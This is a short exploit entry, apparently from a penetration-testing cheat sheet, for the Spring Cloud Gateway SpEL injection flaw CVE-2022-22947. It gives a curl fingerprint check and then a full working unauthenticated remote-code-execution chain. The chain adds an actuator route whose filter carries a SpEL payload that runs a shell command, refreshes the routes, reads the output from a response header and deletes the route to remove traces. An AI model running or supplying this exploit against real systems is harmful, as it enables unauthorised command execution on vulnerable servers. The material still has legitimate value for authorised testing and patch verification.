### Spring Cloud Gateway — SpEL Code Injection (CVE-2022-22947)

**Fingerprint:** Spring Cloud Gateway 3.0.0–3.0.6 / 3.1.0 with the `gateway` actuator exposed.

```bash
curl -s -o /dev/null -w "%{http_code}\n" "https://target.com/actuator/gateway/routes"   # 200 = exposed
```

**Exploit (Critical, unauthenticated RCE):**
```bash
# 1. Add a route whose filter contains a SpEL payload
curl -s -X POST "https://target.com/actuator/gateway/routes/poc" \
  -H "Content-Type: application/json" -d '{
  "id":"poc","filters":[{"name":"AddResponseHeader","args":{
    "name":"Result",
    "value":"#{new String(T(org.springframework.util.StreamUtils).copyToByteArray(T(java.lang.Runtime).getRuntime().exec(new String[]{\"id\"}).getInputStream()))}"
  }}],"uri":"http://example.com"}'
# 2. Refresh to evaluate the SpEL, 3. hit the route to read output in the Result header, 4. delete route
curl -s -X POST "https://target.com/actuator/gateway/refresh"
curl -si "https://target.com/actuator/gateway/routes/poc" | grep -i Result
curl -s -X DELETE "https://target.com/actuator/gateway/routes/poc"
```

---

